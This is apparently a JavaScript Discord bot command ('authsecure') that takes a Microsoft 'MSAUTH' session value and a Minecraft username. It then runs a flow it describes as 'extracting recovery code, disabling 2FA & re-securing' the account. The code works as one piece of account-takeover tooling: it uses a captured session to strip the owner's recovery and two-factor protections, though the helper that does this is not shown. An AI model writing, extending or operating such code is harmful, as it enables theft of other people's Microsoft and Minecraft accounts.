const { ActionRowBuilder, ButtonBuilder, ButtonStyle } = require('discord.js');
const generateuid = require('../../utils/generateuid');
const mcregex = require('../../utils/utils/mcregex');
const { queryParams } = require('../../../db/database');
const { loadUserSecureSettings, secureViaExtractedRecovery } = require('../../utils/secure/otpRecoveryFlow');

module.exports = {
    name: "authsecure",
    userOnly: true,
    callback: async (client, interaction) => {
        const dbExec = client.queryParams || queryParams;
        const msauth = interaction.fields.getTextInputValue('msauth');
        const mcign = interaction.components[1]?.components[0]?.value ? interaction.components[1].components[0].value.trim() : null;

        if (mcign && !mcregex(mcign)) {
            return interaction.reply({
                content: "Please enter a valid minecraft username!",
                ephemeral: true
            });
        }
        if (!msauth || msauth.length < 1) {
            return interaction.reply({ content: `Invalid MSAUTH`, ephemeral: true });
        }

        const settings = await loadUserSecureSettings(dbExec, interaction.user.id);

        await interaction.deferReply({ ephemeral: true });

        const uid = await generateuid();
        const embed = {
            title: 'Logged in — extracting recovery code, disabling 2FA & re-securing...',
            color: 0x808080
        };
        const components = [
            new ActionRowBuilder().addComponents(
                new ButtonBuilder()
                    .setCustomId(`status|${uid}`)
                    .setLabel('⏳ Status')
                    .setStyle(ButtonStyle.Primary)
            )
        ];

        await interaction.editReply({ embeds: [embed], components });
        await interaction.user.send({ embeds: [embed], components }).catch(() => {});

        try {
            await secureViaExtractedRecovery({
                client,
                interaction,
                host: msauth,
                email: null,
                mcign,
                settings,
                uid
            });
        } catch (error) {
            console.error("[AUTH_SECURE] Error:", error);
            await interaction.editReply({
                embeds: [{
                    title: `Error Securing Account`,
                    description: `An error occurred while securing your account.`,
                    color: 0xff0000
                }]
            }).catch(() => {});
        }
    }
};
